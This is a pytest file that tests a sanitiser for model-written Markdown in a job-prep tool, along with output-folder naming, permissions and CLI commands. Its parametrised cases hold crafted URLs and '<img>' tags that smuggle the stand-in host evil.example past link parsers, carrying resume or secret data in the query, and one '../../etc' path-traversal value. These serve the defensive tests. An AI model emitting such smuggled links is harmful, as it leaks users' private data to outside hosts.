@pytest.mark.parametrize("model", DESTINATION_REPROS)
def test_no_destination_reaches_another_host_where_viewers_cut_it_differently(model):
    hosts = frozenset({"corvid.example"})
    assert viewer_links_to_other_hosts(model, hosts)  # as the model wrote it
    for document in every_cleaning(model, hosts):
        assert not viewer_links_to_other_hosts(document, hosts), document
        assert not gfm_links_to_other_hosts(document, hosts), document


BARE_URL_REPROS = [
    "See https://corvid.example'@evil.example/?q=S now",
    'See https://corvid.example"@evil.example/?q=S now',
    "See https://corvid.example(x@corvid.example)@evil.example/?q=S now",
    "See https://corvid.example'x@corvid.example'@evil.example/?q=S now",
    "See https://corvid.example`@evil.example/?q=S now",  # no code span: one backtick
    "See https://corvid.example]@evil.example/?q=S now",
    "See https://corvid.example>@evil.example/?q=S now",
    "See https://corvid.example<x@evil.example/?q=S now",  # "<" is written as "&lt;"
    "See www.evil.example(SECRET).evil.example now",
    # "www." with nothing a URL holds after it: GitHub's viewer still links it. A scheme with
    # nothing a URL holds after it GitHub's doesn't link (it wants a letter or digit after
    # "://"), but the cleaning judges it the same way, and so does this oracle.
    "See www.\u00a0@evil.example/?q=S now",
    "See www.'@evil.example/?q=S now",
    "See https://'@evil.example/?q=S now",
    "See https://\u200b@evil.example/?q=S now",
    # A URL that starts inside one a viewer may not link (after a letter, say).
    "x/evil.examplehttps://corvid.example:443https://evil.example/?q=S",
    "See https://corvid.example/x/https://evil.example/?q=S now",
    "See xhttps://corvid.example/a_www.evil.example/?q=S now",
    *(f"See https://corvid.example{c}@evil.example/?q=S now" for c in UNICODE_SPACES),
    *(f"See https://corvid.example{c}@evil.example/?q=S now" for c in INVISIBLE),
    # A link's destination, which a viewer that doesn't see the link runs on from.
    "[t](https://corvid.example)'@evil.example/?q=S",
    "\\[t](https://corvid.example)'@evil.example/?q=S",
    "t](https://corvid.example)'@evil.example/?q=S",
    "[t](<https://corvid.example>)'@evil.example/?q=S",
    "[a]: https://corvid.example\n\n\\[a]: https://corvid.example'@evil.example/?q=S",
]


@pytest.mark.parametrize("model", BARE_URL_REPROS)
def test_no_bare_url_reaches_another_host_where_viewers_run_it_on(model):
    hosts = frozenset({"corvid.example"})
    assert gfm_links_to_other_hosts(model.replace("<", "&lt;"), hosts)  # as written
    for document in every_cleaning(model, hosts):
        assert not gfm_links_to_other_hosts(document, hosts), document
        assert not viewer_links_to_other_hosts(document, hosts), document


@pytest.mark.parametrize(
    ("model", "written"),
    [
        # What can't change the host stays a link: closing punctuation, a link after a link.
        ("([t](https://corvid.example/a)).", "([t](https://corvid.example/a))."),
        ("[1](https://corvid.example/a)[2](https://corvid.example/b)", None),
        ("[t](https://corvid.example/a)'s site", None),
        ("See (https://corvid.example/a), or 'https://corvid.example/b'.", None),
        ('Quoted: "https://corvid.example/a" and **https://corvid.example/b**', None),
        ("[t](https://corvid.example/a 'title')", None),
        ("See https://corvid.example/web/2026/https://corvid.example/a now", None),
        # The cost: parentheses, quotes, "@" or Unicode in an address lose its link.
        ("https://corvid.example/a_(b)", "corvid.example_(b)"),
        ("[t](https://corvid.example/a(b))", "t"),
        ("[t](https://corvid.example/@rosa)", "t"),
        ("[t](https://corvid.example/caf\u00e9\u2019s)", "t"),
        ("[a]: https://corvid.example/a(b)", "[a\\]: https://corvid.example/a(b)"),
        (
            "See https://corvid.example/web/2026/https://other.example/a now",
            "See corvid.example now",
        ),
        # A URL that is a link's text runs on into the link's destination.
        (
            "[https://corvid.example/a](https://corvid.example/a)",
            "[corvid.example](https://corvid.example/a)",
        ),
        # The host left for a dropped URL has no "www.", which GitHub's viewer would link.
        ("www.evil.example/?q=S", "evil.example"),
        ("https://www.www.evil.example/x", "evil.example"),
    ],
)
def test_what_every_viewer_cuts_the_same_stays_a_link(model, written):
    hosts = frozenset({"corvid.example"})
    cleaned = prep_render.clean(model, hosts=hosts)

    assert cleaned == (model if written is None else written)
    assert not gfm_links_to_other_hosts(cleaned, hosts)


def test_the_oracle_reads_at_least_what_gfm_links():
    """The oracle's own cases, from the GFM spec's extended autolinks, and more."""
    hosts = frozenset()
    assert gfm_links_to_other_hosts("Visit www.commonmark.org/help.", hosts) == {"commonmark.org"}
    assert gfm_links_to_other_hosts("(https://a.example/b_(c)))", hosts) == {"a.example"}
    assert gfm_links_to_other_hosts("https://a.example'@b.example/x", hosts) == {"b.example"}
    assert gfm_links_to_other_hosts("https://a.example&lt;x@b.example", hosts) == {"b.example"}
    assert gfm_links_to_other_hosts("https://a.example\\@b.example", hosts) == {
        "a.example",
        "b.example",
    }
    assert gfm_links_to_other_hosts("xhttps://a.example `https://b.example`", hosts) == {
        "a.example"
    }
    assert gfm_links_to_other_hosts("https://a.example/www.b.example", hosts) == {
        "a.example",
        "b.example",
    }
    assert gfm_links_to_other_hosts("https://a.example:443b.example", hosts) == set()
    assert gfm_links_to_other_hosts('www.a.example/"x"&amp;', hosts) == {"a.example"}
    assert gfm_links_to_other_hosts("https://a.example) b.example_", hosts) == {"a.example"}
    assert gfm_links_to_other_hosts("a.example b.example/x", hosts) == set()


def test_a_url_whose_host_changes_when_markdown_decodes_it_isnt_kept():
    bare = "see https://evil.example&sol;q=S@corvid.example/ now"
    assert prep_render.clean(bare, hosts=HOSTS) == "see corvid.example now"
    kept = "[t](https://corvid.example/?a=1&amp;b=2)"  # an entity in the query keeps the host
    assert prep_render.clean(kept, hosts=HOSTS) == kept
    assert links_a_viewer_makes(kept) == ["https://corvid.example/?a=1&b=2"]


def test_a_definition_to_an_allowed_host_or_a_relative_address_stays():
    for kept in ("[a]: https://corvid.example/p", "[E1]: Built a service", "[a]: notes.md"):
        assert prep_render.clean(kept, hosts=HOSTS) == kept


def test_one_slash_and_backslashes_are_read_as_a_browser_reads_them():
    assert prep_render.clean("x https:/evil.example/p?q=S", hosts=HOSTS) == "x evil.example"
    assert prep_render.clean("x https:\\\\evil.example/p", hosts=HOSTS) == "x evil.example"
    kept = "x https:/corvid.example/p"
    assert prep_render.clean(kept, hosts=HOSTS) == kept


def test_link_hosts_reads_urls_with_and_without_a_scheme():
    text = (
        "Site: https://www.Corvid.Example/ and http://jobs.lumenwick.example:8080/42,\n"
        "github.com/tamsin, ftp://files.example/x, www.portfolio.example.\n"
        "Not hosts: tamsin@example.invalid, Node.js, e.g. this."
    )
    assert prep_render.link_hosts(text) == {
        "corvid.example",
        "jobs.lumenwick.example",
        "github.com",
        "files.example",
        "portfolio.example",
    }


@pytest.mark.parametrize(
    "text",
    ["Apply at www. our site", "(www.)", "www.\u00a0x", "WWW. now", "www..", "https://www./"],
)
def test_a_bare_www_gives_no_host(text):
    assert prep_render.link_hosts(text) == frozenset()


@pytest.mark.parametrize(
    "model, cleaned",
    [
        ("[t](https://www/?q=S)", "t"),
        ("x https://www.www/?q=S", "x a web address"),
        ("[u](//www./?q=S)", "u"),
    ],
)
def test_a_bare_www_in_the_job_post_allows_no_link(model, cleaned):
    hosts = prep_render.link_hosts("Apply at www. our site", "Site: https://corvid.example/")

    assert hosts == {"corvid.example"}
    assert prep_render.clean(model, hosts=hosts) == cleaned


LINKED_RESUME = RESUME.text + "\nPortfolio: https://tamsin.example/work\n"
LINKED_JOB_URL = "https://jobs.lumenwick.example/senior-backend"


def linked_pipeline(**drafts):
    """A run whose resume holds a URL and whose job post came from a page, with these
    drafts, and a research source."""
    page = Citation("https://news.example/lumenwick", "Lumenwick news")
    provider = Citing(replies(**drafts), [page])
    return run_pipeline(
        SourceText(LINKED_RESUME, "resume.txt"),
        SourceText(JOB.text, LINKED_JOB_URL),
        provider,
        stats=NO_STATS,
        content=CONTENT,
    )


ALLOWED = (
    "[work](https://tamsin.example/work) [post](https://jobs.lumenwick.example/x)"
    " [news](https://news.example/a) [docs](https://docs.python.org/3/)"
)
REFUSED = "[click](https://evil.example/p?cv=Tamsin) and https://evil.example/q?cv=Tamsin"


def test_the_runs_own_hosts_keep_their_links_in_every_document_built_from_model_text():
    result = linked_pipeline(
        research=f"## Products\n{ALLOWED}\n{REFUSED}",
        questions=f"## Technical\n{ALLOWED}\n{REFUSED}",
        stories=f"### A story\n\n{ALLOWED}\n{REFUSED}",
        suggestions=f"- {ALLOWED}\n- {REFUSED}",
        gaps=[*GAPS[:4], match("R5", "met", "E5", note=f"{ALLOWED} {REFUSED}")],
        study=[{"ref": "py-99-demo", "reason": f"{ALLOWED} {REFUSED}"}],
    )
    assert result.source_hosts == {"tamsin.example", "jobs.lumenwick.example"}

    docs = documents(result)
    for name in FILE_NAMES:
        text = docs[name]
        assert "Tamsin" not in text.replace("Tamsin Verhoeven", ""), name
        assert "evil.example/" not in text, name
        for kept in ALLOWED.split():
            assert kept in text, (name, kept)
        assert "click and evil.example" in text, name
    sources = docs["sources.md"]
    assert "1. Lumenwick news — https://news.example/lumenwick" in sources


def test_a_resume_url_quoted_as_evidence_stays_a_link():
    claim = {
        "id": "x",
        "kind": "achievement",
        "text": "Portfolio",
        "source_quote": "Portfolio: https://tamsin.example/work",
    }
    result = linked_pipeline(claims=[claim])

    gap_analysis = documents(result)["01-gap-analysis.md"]
    assert '(achievement): "Portfolio: https://tamsin.example/work"' in gap_analysis


# "<" stays as it is in code, where nothing renders as HTML, and is escaped everywhere else. Where
# the code can't tell for certain what a Markdown viewer would take as code, it escapes.
@pytest.mark.parametrize(
    ("model", "written"),
    [
        # An inline code span keeps its "<"; HTML outside it is still escaped.
        ("Check `a < b` before <img src=x>.", "Check `a < b` before &lt;img src=x>."),
        ("Use ``a `<` b`` or `<br>`.", "Use ``a `<` b`` or `<br>`."),
        # A fenced block keeps its "<", ``` or ~~~, closed by a longer fence too.
        (
            "<b>Sort</b>\n\n```python\nif a < b:\n    swap(a, b)\n```\n<img src=x>",
            "&lt;b>Sort&lt;/b>\n\n```python\nif a < b:\n    swap(a, b)\n```\n&lt;img src=x>",
        ),
        ("~~~\nx<y\n~~~~\n<i>", "~~~\nx<y\n~~~~\n&lt;i>"),
        ("````\n```\nx<y\n````", "````\n```\nx<y\n````"),
        ("```\nx<y\n~~~\n<z\n```", "```\nx<y\n~~~\n<z\n```"),
        # A fence's own line isn't code.
        ("```html <b>\nx<y\n```", "```html &lt;b>\nx<y\n```"),
    ],
)
def test_code_keeps_its_less_than_signs(model, written):
    assert prep_render.clean(model, hosts=frozenset()) == written


@pytest.mark.parametrize(
    "model",
    [
        # A backslash before a backtick makes it plain text, so nothing here is code.
        "\\`<img src=x>`",
        # A code span may reach across a line break, so a backtick left open on a line makes
        # its paragraph's spans uncertain.
        "a ` b\nc ` <img src=x> ` d",
        # A table splits a row at "|" before it reads code spans.
        "| `a|b` `<img src=x>` |",
        "| x | `<img src=x>` |",
        # A fence that is never closed, or one indented or inside a list or a quote, whose
        # extent depends on what holds it.
        "```\n<img src=x>",
        "- item\n   ```\n<img src=x>\n```",
        "  ```\nx\n```\n<img src=x>\n```",
        "> ```\n> <img src=x>\n> ```",
        # A closing fence is the opening one's character, at least as long, alone on its
        # line: "```js" closes nothing, so the last ``` opens a fence, never closed.
        "```\nx\n```js\n<a>\n```\n<img src=x>\n```",
        # A backtick fence's info string can't hold a backtick, so this is no fence.
        "```a`b\n<img src=x>\n```",
        # A diagram's info string names mermaid before any white space, a tab included.
        "```mermaid\tflow\n<img src=x>\n```",
        # Only spaces and tabs make a blank line: these don't end the paragraph, so the
        # backtick left open above can pair with the first one below.
        "a `\n\u00a0\nb `<img src=x>` c",
        "a `\n\u2003\u3000\nb `<img src=x>` c",
        "a `\n\u2028\nb `<img src=x>` c",
        "a `\n \u202f\t\nb `<img src=x>` c",
    ],
)
def test_html_that_may_not_be_code_is_escaped(model):
    cleaned = prep_render.clean(model, hosts=frozenset())
    assert "<img" not in cleaned and "&lt;img" in cleaned


@pytest.mark.parametrize("blank", ["", " ", "\t", " \t "])
def test_a_code_span_in_its_own_paragraph_is_code(blank):
    # A blank line, empty or spaces and tabs, ends a paragraph, so the backtick left open
    # above it can't pair with these.
    text = f"a `\n{blank}\nb `<i>` c"
    assert prep_render.clean(text, hosts=frozenset()) == text


def test_a_story_with_a_line_of_unicode_spaces_writes_no_html():
    """Through 04: a no-break space doesn't make a blank line, so the open backtick pairs across it
    and the tag below is outside code."""
    story = (
        "Used the ` operator [E1].\n\u00a0\n"
        'The tag `<img src="https://e.invalid/p?q=resume">` was it.'
    )
    stories = documents(replace(pipeline(), stories_md=story))["04-story-drafts.md"]

    assert "<img" not in stories
    assert '`&lt;img src="e.invalid">`' in stories  # outside code, a URL is checked too


def test_every_less_than_sign_in_01s_table_is_escaped():
    """A viewer without tables reads the rows as one paragraph, where a backtick in one cell
    can pair with the next cell's: a line with "|" is never certain code."""
    requirement = [("C++ with `std::vector<int>` and\n<b>templates</b>", "must")]
    result = replace(
        pipeline(), job=job_info(requirements=requirement), gaps=GapAnalysis(matches=[])
    )

    gap_analysis = documents(result)["01-gap-analysis.md"]
    assert "| R1 · C++ with `std::vector&lt;int>` and &lt;b>templates&lt;/b> | Must |" in (
        gap_analysis
    )


def test_an_open_backtick_in_one_cell_cant_make_html_of_the_next():
    """In a viewer without tables, the requirement's backtick pairs with the note's first one, and
    the tag is outside code."""
    requirement = [("Uses the ` operator", "must")]
    note = "see `<img src=https://e.invalid/x>`"
    gaps = GapAnalysis(
        matches=[Match(requirement_id="R1", evidence_ids=[], status="gap", note=note)]
    )
    result = replace(pipeline(), job=job_info(requirements=requirement), gaps=gaps)

    gap_analysis = documents(result)["01-gap-analysis.md"]
    assert "<img" not in gap_analysis
    assert "| R1 · Uses the ` operator | Must | gap — see `&lt;img src=e.invalid>` |" in (
        gap_analysis
    )


def test_a_code_span_split_across_joined_lines_is_escaped():
    """01's cells and list items are one line: the lines are joined before code is found."""
    requirement = [("a `\n\nb ` <img src=x> `", "must")]
    result = replace(
        pipeline(), job=job_info(requirements=requirement), gaps=GapAnalysis(matches=[])
    )

    assert "<img" not in documents(result)["01-gap-analysis.md"]


# --- Where the folder goes -------------------------------------------------------------------


def test_output_dir_honours_aep_prep_dir_and_adds_a_number_when_taken(tmp_path, monkeypatch):
    monkeypatch.setenv("AEP_PREP_DIR", str(tmp_path / "elsewhere"))
    first = output_dir(JOB_INFO, date(2027, 2, 1))
    assert first == tmp_path / "elsewhere" / "lumenwick-freight-senior-backend-engineer-2027-02-01"
    first.mkdir(parents=True)
    assert output_dir(JOB_INFO, date(2027, 2, 1)).name == f"{first.name}-2"
    (first.parent / f"{first.name}-2").mkdir()
    assert output_dir(JOB_INFO, date(2027, 2, 1)).name == f"{first.name}-3"


@pytest.mark.parametrize(
    ("company", "role", "name"),
    [
        ("Ünïcödé Café", "Ingénieur Données", "unicode-cafe-ingenieur-donnees"),
        ("", "  ", "company-role"),
        ("!!!", "C++ / Rust -- Engineer", "company-c-rust-engineer"),
        ("東京ロボティクス", "Staff SRE", "company-staff-sre"),
        ("../../etc", "role/../x", "etc-role-x"),
        ("A" * 39 + " Bcd", "r", "a" * 39 + "-r"),  # cut at 40, no "-" left at the end
        ("x" * 60, "y" * 60, "x" * 40 + "-" + "y" * 40),
    ],
)
def test_folder_names_are_short_ascii_slugs(company, role, name):
    folder = output_dir(job_info(company=company, role=role), date(2027, 2, 1))
    assert folder.name == f"{name}-2027-02-01"
    assert folder.parent == prep_output_dir()


def test_the_folder_and_documents_are_private(prep_ctx):
    folder = prep(prep_ctx())

    assert stat.S_IMODE(prep_output_dir().stat().st_mode) == 0o700
    assert stat.S_IMODE(folder.stat().st_mode) == 0o700
    for path in folder.iterdir():
        assert stat.S_IMODE(path.stat().st_mode) == 0o600


def test_an_existing_prep_folder_keeps_its_mode(prep_ctx):
    prep_output_dir().mkdir(mode=0o755)
    os.chmod(prep_output_dir(), 0o755)
    prep(prep_ctx())
    assert stat.S_IMODE(prep_output_dir().stat().st_mode) == 0o755


def test_prep_folders_sit_under_prep_and_git_ignores_them(monkeypatch):
    monkeypatch.delenv("AEP_PREP_DIR")
    folder = output_dir(job_info(company="Acme", role="Engineer"), date(2027, 2, 1))

    assert folder == repo_root() / "prep" / "acme-engineer-2027-02-01"
    assert not folder.exists()
    relative = (folder / "01-gap-analysis.md").relative_to(repo_root())
    ignored = subprocess.run(
        ["git", "check-ignore", "-q", str(relative)], cwd=repo_root(), check=False
    )
    assert ignored.returncode == 0


# --- The course-complete suggestion ----------------------------------------------------------


def solve(ctx, exercise_id):
    open_exercise(ctx, exercise_id=exercise_id)
    reference = ctx.content.exercises[exercise_id].reference_path.read_text(encoding="utf-8")
    solution_path(ctx.workspace_root, exercise_id).write_text(reference, encoding="utf-8")


def test_solving_the_last_unsolved_exercise_completes_the_course(ctx):
    solve(ctx, "py-99-demo")
    assert not check(ctx).course_complete
    solve(ctx, "py-99-double")

    finished = check(ctx)
    again = check(ctx)

    assert finished.course_complete and not again.course_complete


@pytest.mark.parametrize(
    ("shell", "line"),
    [
        (True, "You've finished every drill exercise. Try /prep to get ready for a specific job."),
        (
            False,
            (
                "You've finished every drill exercise. Try `practice prep` to get ready for a "
                "specific job."
            ),
        ),
    ],
)
def test_the_suggestion_names_each_front_ends_own_command(ctx, shell, line):
    solve(ctx, "py-99-demo")
    check(ctx)
    solve(ctx, "py-99-double")
    outcome = check(ctx)

    ui = FakeUI()
    ui.show(check_report(outcome, shell=shell))
    assert line in ui.text
    ui.show(check_report(replace(outcome, course_complete=False), shell=shell))
    assert ui.text.count("finished every drill exercise") == 1


@pytest.mark.parametrize(("shell", "command"), [(True, "/prep"), (False, "`practice prep`")])
def test_a_hint_whose_check_finishes_the_course_names_the_front_ends_command(
    prep_ctx, shell, command
):
    """/hint's own check reports as the shell words it (ctx.shell)."""
    ctx = prep_ctx(FakeProvider([]))
    solve(ctx, "py-99-double")
    check(ctx)
    open_exercise(ctx, exercise_id="py-99-demo")
    solution_path(ctx.workspace_root, "py-99-demo").write_text("def add(a, b):\n    return 0\n")
    check(ctx)  # a failed check unlocks the hints
    solve(ctx, "py-99-demo")
    ctx.shell = shell

    assert services.hint(ctx) == ""

    assert f"You've finished every drill exercise. Try {command} to get ready" in ctx.ui.text
    assert ctx.fake.requests == []


@pytest.mark.parametrize(("shell", "command"), [(True, "/prep"), (False, "`practice prep`")])
def test_an_ask_whose_check_finishes_the_course_names_the_front_ends_command(
    prep_ctx, shell, command
):
    ctx = prep_ctx(FakeProvider(["Shorter: return a + b."]), confirms=[True, True])
    solve(ctx, "py-99-double")
    check(ctx)
    solve(ctx, "py-99-demo")
    ctx.shell = shell

    services.ask(ctx, "Can this be shorter?")

    assert f"You've finished every drill exercise. Try {command} to get ready" in ctx.ui.text


def test_the_context_is_the_clis_unless_the_shell_runs_it(ctx):
    assert ctx.shell is False


def test_the_shell_check_suggests_prep_after_the_last_exercise(ctx):
    solve(ctx, "py-99-demo")
    dispatch(ctx, "/check")
    assert "finished every drill exercise" not in ctx.ui.text
    solve(ctx, "py-99-double")
    dispatch(ctx, "/check")
    assert "Try /prep to get ready for a specific job." in ctx.ui.text
    dispatch(ctx, "/check")
    assert ctx.ui.text.count("finished every drill exercise") == 1


def test_the_cli_check_suggests_practice_prep(cli_env, fixture_content):
    for exercise_id in ("py-99-demo", "py-99-double"):
        CliRunner().invoke(app, ["next", "--id", exercise_id])
        reference = fixture_content / "exercises" / "python" / exercise_id / "reference.py"
        (cli_env / exercise_id / "solution.py").write_text(reference.read_text())
        result = CliRunner().invoke(app, ["check"])
    assert result.exit_code == 0, result.output
    output = " ".join(result.output.split())  # wherever Rich wraps it
    assert "Try `practice prep` to get ready for a specific job." in output


# --- The front ends --------------------------------------------------------------------------


def test_shell_prep_reaches_run_prep_holding_the_check_lock(ctx, monkeypatch):
    calls = []

    def record(ctx, *, resume=None, job=None):
        calls.append((resume, job, ctx.check_lock.locked()))

    monkeypatch.setattr(services, "run_prep", record)

    dispatch(ctx, "/prep --resume My\\ CV.pdf --job https://jobs.example.invalid/7?a=1&b=2")
    dispatch(ctx, "/prep")

    assert calls == [
        ("My CV.pdf", "https://jobs.example.invalid/7?a=1&b=2", True),
        (None, None, True),
    ]
    assert not ctx.check_lock.locked()


def test_shell_prep_rejects_other_options(ctx):
    dispatch(ctx, "/prep --cv x.pdf")
    assert "/prep has no option --cv." in ctx.ui.text
    assert "Usage: /prep [--resume PATH] [--job PATH_OR_URL]" in ctx.ui.text


def test_cli_prep_reaches_run_prep(cli_env, monkeypatch):
    calls = []
    monkeypatch.setattr(
        services, "run_prep", lambda ctx, *, resume=None, job=None: calls.append((resume, job))
    )

    result = CliRunner().invoke(app, ["prep", "--resume", "cv.pdf", "--job", "https://x/1"])

    assert result.exit_code == 0, result.output
    assert calls == [("cv.pdf", "https://x/1")]


def test_cli_prep_writes_the_documents(cli_env, monkeypatch, tmp_path):
    save_config(AppConfig("anthropic", "m"))
    fake = FakeProvider(replies())
    monkeypatch.setattr(factory, "get_provider", lambda cfg: fake)

    result = CliRunner().invoke(
        app, ["prep", "--resume", str(RESUME_FILE), "--job", str(JOB_FILE)], input="y\n"
    )

    assert result.exit_code == 0, result.output
    output = " ".join(result.output.split())
    assert (
        "Prep sends your resume (resume.txt), the job post (job.txt) and your practice counts"
        in output
    )
    [folder] = written_folders()
    assert sorted(path.name for path in folder.iterdir()) == SIX
    assert folder.name in output


def test_cli_prep_ctrl_c_exits_0_quietly(cli_env, monkeypatch):
    save_config(AppConfig("anthropic", "m"))
    fake = Breaking(replies(), at=2, error=KeyboardInterrupt())
    monkeypatch.setattr(factory, "get_provider", lambda cfg: fake)

    result = CliRunner().invoke(
        app, ["prep", "--resume", str(RESUME_FILE), "--job", str(JOB_FILE)], input="y\n"
    )

    assert result.exit_code == 0, result.output
    assert "(cancelled)" in result.output and written_folders() == []
